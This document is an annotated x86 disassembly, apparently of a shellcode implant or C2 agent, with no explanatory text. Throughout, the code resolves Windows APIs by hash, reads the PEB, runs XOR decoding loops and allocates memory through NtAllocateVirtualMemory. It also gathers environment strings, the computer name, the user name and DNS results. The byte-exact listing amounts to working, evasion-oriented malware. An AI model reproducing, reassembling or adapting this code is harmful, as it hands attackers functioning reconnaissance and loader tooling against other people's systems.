00001ca3: 74 1e                      je 0x1cc3
00001ca5: 31 c0                      xor eax, eax
00001ca7: eb 0a                      jmp 0x1cb3
00001ca9: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001cb0: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00001cb3: 30 0c 02                   xor byte ptr [edx + eax], cl
00001cb6: 8b 4e 0c                   mov ecx, dword ptr [esi + 0xc]
00001cb9: 83 c0 01                   add eax, 1
00001cbc: 39 c1                      cmp ecx, eax
00001cbe: 77 f0                      ja 0x1cb0
00001cc0: 8b 46 08                   mov eax, dword ptr [esi + 8]
00001cc3: 83 f8 04                   cmp eax, 4
00001cc6: 0f 84 b0 03 00 00          je 0x207c
00001ccc: 8d 50 fb                   lea edx, [eax - 5]
00001ccf: 83 fa 01                   cmp edx, 1
00001cd2: 0f 86 fb 02 00 00          jbe 0x1fd3
00001cd8: 83 f8 07                   cmp eax, 7
00001cdb: 0f 85 24 fd ff ff          jne 0x1a05
00001ce1: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
00001ce5: c7 44 24 04 20 87 b8 1e    mov dword ptr [esp + 4], 0x1eb88720   ; API hash 0x1eb88720 -> GetEnvironmentStringsA
00001ced: 89 1c 24                   mov dword ptr [esp], ebx
00001cf0: 89 44 24 08                mov dword ptr [esp + 8], eax
00001cf4: e8 a7 f2 ff ff             call 0xfa0
00001cf9: c7 44 24 04 e6 82 88 21    mov dword ptr [esp + 4], 0x218882e6   ; API hash 0x218882e6 -> FreeEnvironmentStringsA
00001d01: 89 84 24 94 00 00 00       mov dword ptr [esp + 0x94], eax
00001d08: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
00001d0c: 89 1c 24                   mov dword ptr [esp], ebx
00001d0f: 89 44 24 08                mov dword ptr [esp + 8], eax
00001d13: e8 88 f2 ff ff             call 0xfa0
00001d18: 89 84 24 98 00 00 00       mov dword ptr [esp + 0x98], eax
00001d1f: ff 94 24 94 00 00 00       call dword ptr [esp + 0x94]
00001d26: 89 c5                      mov ebp, eax
00001d28: 85 c0                      test eax, eax
00001d2a: 0f 84 d5 fc ff ff          je 0x1a05
00001d30: 80 38 00                   cmp byte ptr [eax], 0
00001d33: 89 c7                      mov edi, eax
00001d35: 75 1a                      jne 0x1d51
00001d37: eb 5d                      jmp 0x1d96
00001d39: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001d40: 89 3c 24                   mov dword ptr [esp], edi
00001d43: e8 d8 06 00 00             call 0x2420
00001d48: 8d 7c 07 01                lea edi, [edi + eax + 1]
00001d4c: 80 3f 00                   cmp byte ptr [edi], 0
00001d4f: 74 45                      je 0x1d96
00001d51: 8b 46 10                   mov eax, dword ptr [esi + 0x10]
00001d54: 89 3c 24                   mov dword ptr [esp], edi
00001d57: 89 44 24 04                mov dword ptr [esp + 4], eax
00001d5b: e8 f0 06 00 00             call 0x2450
00001d60: 85 c0                      test eax, eax
00001d62: 74 dc                      je 0x1d40
00001d64: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
00001d68: 8b 46 10                   mov eax, dword ptr [esi + 0x10]
00001d6b: 89 04 24                   mov dword ptr [esp], eax
00001d6e: e8 ad 06 00 00             call 0x2420
00001d73: 8b 54 24 2c                mov edx, dword ptr [esp + 0x2c]
00001d77: 8d 7c 02 01                lea edi, [edx + eax + 1]
00001d7b: 89 3c 24                   mov dword ptr [esp], edi
00001d7e: e8 9d 06 00 00             call 0x2420
00001d83: 89 3c 24                   mov dword ptr [esp], edi
00001d86: 89 44 24 04                mov dword ptr [esp + 4], eax
00001d8a: e8 81 f8 ff ff             call 0x1610
00001d8f: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00001d96: 89 2c 24                   mov dword ptr [esp], ebp
00001d99: ff 94 24 98 00 00 00       call dword ptr [esp + 0x98]
00001da0: 83 ec 04                   sub esp, 4
00001da3: e9 5d fc ff ff             jmp 0x1a05
00001da8: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001daf: 90                         nop
00001db0: 89 54 24 04                mov dword ptr [esp + 4], edx
00001db4: 89 44 24 08                mov dword ptr [esp + 8], eax
00001db8: 89 1c 24                   mov dword ptr [esp], ebx
00001dbb: e8 f0 ef ff ff             call 0xdb0
00001dc0: e9 35 fc ff ff             jmp 0x19fa
00001dc5: 8b 94 24 7c 01 00 00       mov edx, dword ptr [esp + 0x17c]
00001dcc: 8b 84 24 80 01 00 00       mov eax, dword ptr [esp + 0x180]
00001dd3: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00001ddb: 8d 44 02 f8                lea eax, [edx + eax - 8]
00001ddf: 89 04 24                   mov dword ptr [esp], eax
00001de2: e8 29 f8 ff ff             call 0x1610
00001de7: c7 44 24 2c 08 00 00 00    mov dword ptr [esp + 0x2c], 8
00001def: 8b 94 24 5c 01 00 00       mov edx, dword ptr [esp + 0x15c]
00001df6: 89 44 24 30                mov dword ptr [esp + 0x30], eax
00001dfa: e9 2c fc ff ff             jmp 0x1a2b
00001dff: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00001e03: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001e09: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001e0d: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001e15: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001e18: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001e1b: 89 04 24                   mov dword ptr [esp], eax
00001e1e: ff 94 24 c4 00 00 00       call dword ptr [esp + 0xc4]
00001e25: 83 ec 0c                   sub esp, 0xc
00001e28: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00001e2f: e9 08 fe ff ff             jmp 0x1c3c
00001e34: 8d 44 02 f0                lea eax, [edx + eax - 0x10]
00001e38: e9 ec fc ff ff             jmp 0x1b29
00001e3d: 8b ac 24 7c 01 00 00       mov ebp, dword ptr [esp + 0x17c]
00001e44: 8b 94 24 80 01 00 00       mov edx, dword ptr [esp + 0x180]
00001e4b: 8d 4c 15 f8                lea ecx, [ebp + edx - 8]
00001e4f: 8b 6c 24 2c                mov ebp, dword ptr [esp + 0x2c]
00001e53: 89 4c 24 38                mov dword ptr [esp + 0x38], ecx
00001e57: 85 ed                      test ebp, ebp
00001e59: 7e 50                      jle 0x1eab
00001e5b: 89 c8                      mov eax, ecx
00001e5d: 89 ca                      mov edx, ecx
00001e5f: 89 e9                      mov ecx, ebp
00001e61: 89 74 24 3c                mov dword ptr [esp + 0x3c], esi
00001e65: 01 c1                      add ecx, eax
00001e67: 31 ed                      xor ebp, ebp
00001e69: 31 c0                      xor eax, eax
00001e6b: 89 ce                      mov esi, ecx
00001e6d: 89 f9                      mov ecx, edi
00001e6f: 0f b6 7c 24 37             movzx edi, byte ptr [esp + 0x37]
00001e74: eb 12                      jmp 0x1e88
00001e76: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001e7d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001e80: 0f b6 8c 04 90 01 00 00    movzx ecx, byte ptr [esp + eax + 0x190]
00001e88: 83 c0 01                   add eax, 1
00001e8b: 30 0a                      xor byte ptr [edx], cl
00001e8d: 83 f8 04                   cmp eax, 4
00001e90: 0f 44 c5                   cmove eax, ebp
00001e93: 83 c2 01                   add edx, 1
00001e96: 39 d6                      cmp esi, edx
00001e98: 75 e6                      jne 0x1e80
00001e9a: 89 f8                      mov eax, edi
00001e9c: 8b 74 24 3c                mov esi, dword ptr [esp + 0x3c]
00001ea0: 88 44 24 37                mov byte ptr [esp + 0x37], al
00001ea4: 8b 84 24 88 01 00 00       mov eax, dword ptr [esp + 0x188]
00001eab: 8b 7c 24 2c                mov edi, dword ptr [esp + 0x2c]
00001eaf: 8b 94 24 8c 01 00 00       mov edx, dword ptr [esp + 0x18c]
00001eb6: 89 7c 24 10                mov dword ptr [esp + 0x10], edi
00001eba: 8b 7c 24 38                mov edi, dword ptr [esp + 0x38]
00001ebe: e9 a2 fb ff ff             jmp 0x1a65
00001ec3: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
00001ec7: c7 44 24 04 2b e8 d4 e1    mov dword ptr [esp + 4], 0xe1d4e82b   ; API hash 0xe1d4e82b -> GetComputerNameExA
00001ecf: 89 1c 24                   mov dword ptr [esp], ebx
00001ed2: 89 44 24 08                mov dword ptr [esp + 8], eax
00001ed6: e8 c5 f0 ff ff             call 0xfa0
00001edb: c7 44 24 04 04 01 00 00    mov dword ptr [esp + 4], 0x104
00001ee3: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001eea: 89 84 24 b0 00 00 00       mov dword ptr [esp + 0xb0], eax
00001ef1: e8 1a f7 ff ff             call 0x1610
00001ef6: 31 d2                      xor edx, edx
00001ef8: 8d 8c 24 90 01 00 00       lea ecx, [esp + 0x190]
00001eff: c7 84 24 90 01 00 00 04 01 00 00 mov dword ptr [esp + 0x190], 0x104
00001f0a: 83 7e 08 01                cmp dword ptr [esi + 8], 1
00001f0e: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00001f15: 0f 94 c2                   sete dl
00001f18: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001f1c: 83 c2 01                   add edx, 1
00001f1f: 89 44 24 04                mov dword ptr [esp + 4], eax
00001f23: 89 14 24                   mov dword ptr [esp], edx
00001f26: ff 94 24 b0 00 00 00       call dword ptr [esp + 0xb0]
00001f2d: 83 ec 0c                   sub esp, 0xc
00001f30: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00001f37: e9 d0 fa ff ff             jmp 0x1a0c
00001f3c: 8d 84 24 90 01 00 00       lea eax, [esp + 0x190]
00001f43: 89 1c 24                   mov dword ptr [esp], ebx
00001f46: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001f4e: 89 44 24 04                mov dword ptr [esp + 4], eax
00001f52: c7 84 24 90 01 00 00 61 64 76 61 mov dword ptr [esp + 0x190], 0x61766461   ; literal "adva"
00001f5d: c7 84 24 94 01 00 00 70 69 33 32 mov dword ptr [esp + 0x194], 0x32336970   ; literal "pi32"
00001f68: c6 84 24 98 01 00 00 00    mov byte ptr [esp + 0x198], 0
00001f70: e8 eb ee ff ff             call 0xe60
00001f75: 89 44 24 6c                mov dword ptr [esp + 0x6c], eax
00001f79: 85 c0                      test eax, eax
00001f7b: 0f 84 84 fa ff ff          je 0x1a05
00001f81: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f85: c7 44 24 04 07 90 b6 81    mov dword ptr [esp + 4], 0x81b69007   ; API hash 0x81b69007 -> GetUserNameA
00001f8d: 89 1c 24                   mov dword ptr [esp], ebx
00001f90: e8 0b f0 ff ff             call 0xfa0
00001f95: c7 44 24 04 04 01 00 00    mov dword ptr [esp + 4], 0x104
00001f9d: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001fa4: 89 44 24 78                mov dword ptr [esp + 0x78], eax
00001fa8: e8 63 f6 ff ff             call 0x1610
00001fad: 8d 54 24 48                lea edx, [esp + 0x48]
00001fb1: c7 44 24 48 04 01 00 00    mov dword ptr [esp + 0x48], 0x104
00001fb9: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00001fc0: 89 54 24 04                mov dword ptr [esp + 4], edx
00001fc4: 89 04 24                   mov dword ptr [esp], eax
00001fc7: ff 54 24 78                call dword ptr [esp + 0x78]
00001fcb: 83 ec 08                   sub esp, 8
00001fce: e9 32 fa ff ff             jmp 0x1a05
00001fd3: 8d 84 24 90 01 00 00       lea eax, [esp + 0x190]
00001fda: 89 1c 24                   mov dword ptr [esp], ebx
00001fdd: bf 70 69 00 00             mov edi, 0x6970
00001fe2: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001fea: 89 44 24 04                mov dword ptr [esp + 4], eax
00001fee: c7 84 24 90 01 00 00 64 6e 73 61 mov dword ptr [esp + 0x190], 0x61736e64   ; literal "dnsa"
00001ff9: 66 89 bc 24 94 01 00 00    mov word ptr [esp + 0x194], di
00002001: c6 84 24 96 01 00 00 00    mov byte ptr [esp + 0x196], 0
00002009: e8 52 ee ff ff             call 0xe60
0000200e: c7 44 24 04 e2 48 ca f9    mov dword ptr [esp + 4], 0xf9ca48e2   ; API hash 0xf9ca48e2 -> DnsQuery_A
00002016: 89 44 24 08                mov dword ptr [esp + 8], eax
0000201a: 89 1c 24                   mov dword ptr [esp], ebx
0000201d: 89 44 24 74                mov dword ptr [esp + 0x74], eax
00002021: e8 7a ef ff ff             call 0xfa0
00002026: c7 44 24 04 3a c7 49 1d    mov dword ptr [esp + 4], 0x1d49c73a   ; API hash 0x1d49c73a -> DnsFree
0000202e: 89 84 24 8c 00 00 00       mov dword ptr [esp + 0x8c], eax
00002035: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
00002039: 89 1c 24                   mov dword ptr [esp], ebx
0000203c: 89 44 24 08                mov dword ptr [esp + 8], eax
00002040: e8 5b ef ff ff             call 0xfa0
00002045: 83 7e 08 06                cmp dword ptr [esi + 8], 6
00002049: ba 10 00 00 00             mov edx, 0x10
0000204e: 89 84 24 90 00 00 00       mov dword ptr [esp + 0x90], eax
00002055: b8 05 00 00 00             mov eax, 5
0000205a: 0f 44 c2                   cmove eax, edx
0000205d: 8b 56 10                   mov edx, dword ptr [esi + 0x10]
00002060: 89 1c 24                   mov dword ptr [esp], ebx
00002063: 89 54 24 08                mov dword ptr [esp + 8], edx
00002067: 89 44 24 04                mov dword ptr [esp + 4], eax
0000206b: e8 40 ee ff ff             call 0xeb0
00002070: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
00002077: e9 90 f9 ff ff             jmp 0x1a0c
0000207c: 8d 44 24 48                lea eax, [esp + 0x48]
00002080: 89 1c 24                   mov dword ptr [esp], ebx
00002083: bd 33 32 00 00             mov ebp, 0x3233
00002088: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00002090: 89 44 24 04                mov dword ptr [esp + 4], eax
00002094: c7 44 24 48 77 73 32 5f    mov dword ptr [esp + 0x48], 0x5f327377   ; literal "ws2_"
0000209c: 66 89 6c 24 4c             mov word ptr [esp + 0x4c], bp
000020a1: c6 44 24 4e 00             mov byte ptr [esp + 0x4e], 0
000020a6: e8 b5 ed ff ff             call 0xe60
000020ab: c7 44 24 04 bf cd 70 54    mov dword ptr [esp + 4], 0x5470cdbf   ; API hash 0x5470cdbf -> WSAStartup
000020b3: 89 44 24 08                mov dword ptr [esp + 8], eax
000020b7: 89 1c 24                   mov dword ptr [esp], ebx
000020ba: 89 44 24 70                mov dword ptr [esp + 0x70], eax
000020be: e8 dd ee ff ff             call 0xfa0
000020c3: c7 44 24 04 7c 5d 59 2d    mov dword ptr [esp + 4], 0x2d595d7c   ; API hash 0x2d595d7c -> WSACleanup; literal "|]Y-"
000020cb: 89 44 24 7c                mov dword ptr [esp + 0x7c], eax
000020cf: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
000020d3: 89 1c 24                   mov dword ptr [esp], ebx
000020d6: 89 44 24 08                mov dword ptr [esp + 8], eax
000020da: e8 c1 ee ff ff             call 0xfa0
000020df: c7 44 24 04 42 fb ae 33    mov dword ptr [esp + 4], 0x33aefb42   ; API hash 0x33aefb42 -> gethostbyname
000020e7: 89 84 24 80 00 00 00       mov dword ptr [esp + 0x80], eax
000020ee: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
000020f2: 89 1c 24                   mov dword ptr [esp], ebx
000020f5: 89 44 24 08                mov dword ptr [esp + 8], eax
000020f9: e8 a2 ee ff ff             call 0xfa0
000020fe: c7 44 24 04 2c 9a fb c8    mov dword ptr [esp + 4], 0xc8fb9a2c   ; API hash 0xc8fb9a2c -> inet_ntoa
00002106: 89 84 24 84 00 00 00       mov dword ptr [esp + 0x84], eax
0000210d: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002111: 89 1c 24                   mov dword ptr [esp], ebx
00002114: 89 44 24 08                mov dword ptr [esp + 8], eax
00002118: e8 83 ee ff ff             call 0xfa0
0000211d: c7 04 24 02 02 00 00       mov dword ptr [esp], 0x202
00002124: 89 84 24 88 00 00 00       mov dword ptr [esp + 0x88], eax
0000212b: 8d 84 24 90 01 00 00       lea eax, [esp + 0x190]
00002132: 89 44 24 04                mov dword ptr [esp + 4], eax
00002136: ff 54 24 7c                call dword ptr [esp + 0x7c]
0000213a: 83 ec 08                   sub esp, 8
0000213d: 85 c0                      test eax, eax
0000213f: 75 49                      jne 0x218a
00002141: 8b 46 10                   mov eax, dword ptr [esi + 0x10]
00002144: 89 04 24                   mov dword ptr [esp], eax
00002147: ff 94 24 84 00 00 00       call dword ptr [esp + 0x84]
0000214e: 83 ec 04                   sub esp, 4
00002151: 85 c0                      test eax, eax
00002153: 74 35                      je 0x218a
00002155: 8b 40 0c                   mov eax, dword ptr [eax + 0xc]
00002158: 8b 00                      mov eax, dword ptr [eax]
0000215a: 85 c0                      test eax, eax
0000215c: 74 2c                      je 0x218a
0000215e: 8b 00                      mov eax, dword ptr [eax]
00002160: 89 04 24                   mov dword ptr [esp], eax
00002163: ff 94 24 88 00 00 00       call dword ptr [esp + 0x88]
0000216a: 83 ec 04                   sub esp, 4
0000216d: 89 c7                      mov edi, eax
0000216f: 89 04 24                   mov dword ptr [esp], eax
00002172: e8 a9 02 00 00             call 0x2420
00002177: 89 3c 24                   mov dword ptr [esp], edi
0000217a: 89 44 24 04                mov dword ptr [esp + 4], eax
0000217e: e8 8d f4 ff ff             call 0x1610
00002183: 89 84 24 5c 01 00 00       mov dword ptr [esp + 0x15c], eax
0000218a: ff 94 24 80 00 00 00       call dword ptr [esp + 0x80]
00002191: 8b 84 24 5c 01 00 00       mov eax, dword ptr [esp + 0x15c]
00002198: e9 6f f8 ff ff             jmp 0x1a0c
0000219d: 90                         nop
0000219e: 90                         nop
0000219f: 90                         nop
000021a0: 55                         push ebp
000021a1: 57                         push edi
000021a2: 56                         push esi
000021a3: 53                         push ebx
000021a4: 83 ec 3c                   sub esp, 0x3c
000021a7: 8b 6c 24 60                mov ebp, dword ptr [esp + 0x60]
000021ab: 8b 7c 24 50                mov edi, dword ptr [esp + 0x50]
000021af: 8b 74 24 54                mov esi, dword ptr [esp + 0x54]
000021b3: 8b 5c 24 64                mov ebx, dword ptr [esp + 0x64]
000021b7: 8b 95 28 01 00 00          mov edx, dword ptr [ebp + 0x128]
000021bd: 85 d2                      test edx, edx
000021bf: 75 17                      jne 0x21d8
000021c1: 8b 06                      mov eax, dword ptr [esi]
000021c3: 85 c0                      test eax, eax
000021c5: 0f 84 a5 00 00 00          je 0x2270
000021cb: 83 c4 3c                   add esp, 0x3c
000021ce: 5b                         pop ebx
000021cf: 5e                         pop esi
000021d0: 5f                         pop edi
000021d1: 5d                         pop ebp
000021d2: c3                         ret
000021d3: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000021d7: 90                         nop
000021d8: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000021e0: 8b 85 2c 01 00 00          mov eax, dword ptr [ebp + 0x12c]
000021e6: 89 2c 24                   mov dword ptr [esp], ebp
000021e9: 89 44 24 04                mov dword ptr [esp + 4], eax
000021ed: e8 6e ec ff ff             call 0xe60
000021f2: 89 07                      mov dword ptr [edi], eax
000021f4: 03 40 3c                   add eax, dword ptr [eax + 0x3c]
000021f7: 8b 48 50                   mov ecx, dword ptr [eax + 0x50]
000021fa: 8b 50 2c                   mov edx, dword ptr [eax + 0x2c]
000021fd: 8b 40 1c                   mov eax, dword ptr [eax + 0x1c]
00002200: 89 53 38                   mov dword ptr [ebx + 0x38], edx
00002203: 89 43 34                   mov dword ptr [ebx + 0x34], eax
00002206: 89 4b 30                   mov dword ptr [ebx + 0x30], ecx
00002209: 89 4c 24 04                mov dword ptr [esp + 4], ecx
0000220d: 8b 07                      mov eax, dword ptr [edi]
0000220f: 89 4c 24 28                mov dword ptr [esp + 0x28], ecx
00002213: 89 04 24                   mov dword ptr [esp], eax
00002216: e8 f5 f3 ff ff             call 0x1610
0000221b: 89 43 2c                   mov dword ptr [ebx + 0x2c], eax
0000221e: 8b 07                      mov eax, dword ptr [edi]
00002220: 85 c0                      test eax, eax
00002222: 74 9d                      je 0x21c1
00002224: 89 43 28                   mov dword ptr [ebx + 0x28], eax
00002227: 8d 44 24 2c                lea eax, [esp + 0x2c]
0000222b: 89 44 24 14                mov dword ptr [esp + 0x14], eax
0000222f: 8d 44 24 28                lea eax, [esp + 0x28]
00002233: c7 44 24 10 04 00 00 00    mov dword ptr [esp + 0x10], 4
0000223b: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000223f: 89 7c 24 08                mov dword ptr [esp + 8], edi
00002243: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
0000224b: 89 2c 24                   mov dword ptr [esp], ebp
0000224e: c7 44 24 2c 00 00 00 00    mov dword ptr [esp + 0x2c], 0
00002256: e8 f5 06 00 00             call 0x2950
0000225b: 85 c0                      test eax, eax
0000225d: 75 11                      jne 0x2270
0000225f: 8b 07                      mov eax, dword ptr [edi]
00002261: 89 06                      mov dword ptr [esi], eax
00002263: 85 c0                      test eax, eax
00002265: 0f 85 60 ff ff ff          jne 0x21cb
0000226b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000226f: 90                         nop
00002270: 8b 45 00                   mov eax, dword ptr [ebp]
00002273: c7 44 24 04 11 15 41 df    mov dword ptr [esp + 4], 0xdf411511   ; API hash 0xdf411511 -> NtAllocateVirtualMemory
0000227b: 89 2c 24                   mov dword ptr [esp], ebp
0000227e: 89 44 24 08                mov dword ptr [esp + 8], eax
00002282: e8 19 ed ff ff             call 0xfa0
00002287: 89 85 a4 00 00 00          mov dword ptr [ebp + 0xa4], eax
0000228d: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00002295: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000229d: 89 04 24                   mov dword ptr [esp], eax
000022a0: e8 7b f2 ff ff             call 0x1520
000022a5: 66 89 85 a8 00 00 00       mov word ptr [ebp + 0xa8], ax
000022ac: 8b 85 a4 00 00 00          mov eax, dword ptr [ebp + 0xa4]
000022b2: 89 04 24                   mov dword ptr [esp], eax
000022b5: e8 16 ef ff ff             call 0x11d0
000022ba: 89 85 ac 00 00 00          mov dword ptr [ebp + 0xac], eax
000022c0: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
000022c4: c7 44 24 18 04 00 00 00    mov dword ptr [esp + 0x18], 4
000022cc: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000022d0: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
000022d4: c7 44 24 14 00 30 00 00    mov dword ptr [esp + 0x14], 0x3000
000022dc: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
000022e4: 89 44 24 08                mov dword ptr [esp + 8], eax
000022e8: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
000022f0: 89 2c 24                   mov dword ptr [esp], ebp
000022f3: e8 48 04 00 00             call 0x2740
000022f8: 85 c0                      test eax, eax
000022fa: 0f 85 cb fe ff ff          jne 0x21cb
00002300: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00002304: 8b 00                      mov eax, dword ptr [eax]
00002306: 89 06                      mov dword ptr [esi], eax
00002308: 83 c4 3c                   add esp, 0x3c
0000230b: 5b                         pop ebx
0000230c: 5e                         pop esi
0000230d: 5f                         pop edi
0000230e: 5d                         pop ebp
0000230f: c3                         ret
00002310: 55                         push ebp
00002311: 31 c9                      xor ecx, ecx
00002313: 57                         push edi
00002314: 56                         push esi
00002315: 53                         push ebx
00002316: 83 ec 0c                   sub esp, 0xc
00002319: 8b 44 24 20                mov eax, dword ptr [esp + 0x20]
0000231d: 85 c0                      test eax, eax
0000231f: 74 5c                      je 0x237d
00002321: 8d 50 01                   lea edx, [eax + 1]
00002324: 0f b6 00                   movzx eax, byte ptr [eax]
00002327: 84 c0                      test al, al
00002329: 74 52                      je 0x237d
0000232b: 31 c9                      xor ecx, ecx
0000232d: 31 db                      xor ebx, ebx
0000232f: 89 d5                      mov ebp, edx
00002331: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002338: 89 c2                      mov edx, eax
0000233a: 89 ce                      mov esi, ecx
0000233c: 89 df                      mov edi, ebx
0000233e: 83 c5 01                   add ebp, 1
00002341: c1 e6 04                   shl esi, 4
00002344: 83 e2 0f                   and edx, 0xf
00002347: 0f a4 cf 04                shld edi, ecx, 4
0000234b: 88 14 24                   mov byte ptr [esp], dl
0000234e: 89 c2                      mov edx, eax
00002350: c0 f8 03                   sar al, 3
00002353: c0 fa 06                   sar dl, 6
00002356: 83 e0 08                   and eax, 8
00002359: 02 14 24                   add dl, byte ptr [esp]
0000235c: 09 d0                      or eax, edx
0000235e: 0f be c0                   movsx eax, al
00002361: 99                         cdq
00002362: 89 04 24                   mov dword ptr [esp], eax
00002365: 09 f0                      or eax, esi
00002367: 89 54 24 04                mov dword ptr [esp + 4], edx
0000236b: 89 c1                      mov ecx, eax
0000236d: 8b 44 24 04                mov eax, dword ptr [esp + 4]
00002371: 09 f8                      or eax, edi
00002373: 89 c3                      mov ebx, eax
00002375: 0f b6 45 ff                movzx eax, byte ptr [ebp - 1]
00002379: 84 c0                      test al, al
0000237b: 75 bb                      jne 0x2338
0000237d: 83 c4 0c                   add esp, 0xc
00002380: 89 c8                      mov eax, ecx
00002382: 5b                         pop ebx
00002383: 5e                         pop esi
00002384: 5f                         pop edi
00002385: 5d                         pop ebp
00002386: c3                         ret
00002387: 90                         nop
00002388: 90                         nop
00002389: 90                         nop
0000238a: 90                         nop
0000238b: 90                         nop
0000238c: 90                         nop
0000238d: 90                         nop
0000238e: 90                         nop
0000238f: 90                         nop
00002390: 57                         push edi
00002391: 56                         push esi
00002392: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
00002396: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
0000239a: 8b 4c 24 14                mov ecx, dword ptr [esp + 0x14]
0000239e: 85 c0                      test eax, eax
000023a0: 74 1e                      je 0x23c0
000023a2: 85 f6                      test esi, esi
000023a4: 74 1a                      je 0x23c0
000023a6: 8d 14 08                   lea edx, [eax + ecx]
000023a9: 89 c7                      mov edi, eax
000023ab: 85 c9                      test ecx, ecx
000023ad: 74 06                      je 0x23b5
000023af: 90                         nop
000023b0: a4                         movsb byte ptr es:[edi], byte ptr [esi]
000023b1: 39 d7                      cmp edi, edx
000023b3: 75 fb                      jne 0x23b0
000023b5: 5e                         pop esi
000023b6: 5f                         pop edi
000023b7: c3                         ret
000023b8: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000023bf: 90                         nop
000023c0: 31 c0                      xor eax, eax
000023c2: 5e                         pop esi
000023c3: 5f                         pop edi
000023c4: c3                         ret
000023c5: 90                         nop
000023c6: 90                         nop
000023c7: 90                         nop
000023c8: 90                         nop
000023c9: 90                         nop
000023ca: 90                         nop
000023cb: 90                         nop
000023cc: 90                         nop
000023cd: 90                         nop
000023ce: 90                         nop
000023cf: 90                         nop
000023d0: 56                         push esi
000023d1: 31 c0                      xor eax, eax
000023d3: 53                         push ebx
000023d4: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
000023d8: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
000023dc: 85 db                      test ebx, ebx
000023de: 74 28                      je 0x2408
000023e0: 85 f6                      test esi, esi
000023e2: 75 13                      jne 0x23f7
000023e4: eb 22                      jmp 0x2408
000023e6: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000023ed: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000023f0: 83 c0 01                   add eax, 1
000023f3: 38 ca                      cmp dl, cl
000023f5: 75 19                      jne 0x2410
000023f7: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
000023fb: 0f b6 0c 06                movzx ecx, byte ptr [esi + eax]
000023ff: 84 d2                      test dl, dl
00002401: 75 ed                      jne 0x23f0
00002403: 0f b6 c1                   movzx eax, cl
00002406: f7 d8                      neg eax
00002408: 5b                         pop ebx
00002409: 5e                         pop esi
0000240a: c3                         ret
0000240b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000240f: 90                         nop
00002410: 0f b6 c2                   movzx eax, dl
00002413: 5b                         pop ebx
00002414: 5e                         pop esi
00002415: 29 c8                      sub eax, ecx
00002417: c3                         ret
00002418: 90                         nop
00002419: 90                         nop
0000241a: 90                         nop
0000241b: 90                         nop
0000241c: 90                         nop
0000241d: 90                         nop
0000241e: 90                         nop
0000241f: 90                         nop
00002420: 8b 54 24 04                mov edx, dword ptr [esp + 4]
00002424: 31 c0                      xor eax, eax
00002426: 85 d2                      test edx, edx
00002428: 74 16                      je 0x2440
0000242a: 80 3a 00                   cmp byte ptr [edx], 0
0000242d: 74 19                      je 0x2448
0000242f: 90                         nop
00002430: 83 c0 01                   add eax, 1
00002433: 80 3c 02 00                cmp byte ptr [edx + eax], 0
00002437: 75 f7                      jne 0x2430
00002439: c3                         ret
0000243a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002440: c3                         ret
00002441: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002448: c3                         ret
00002449: 90                         nop
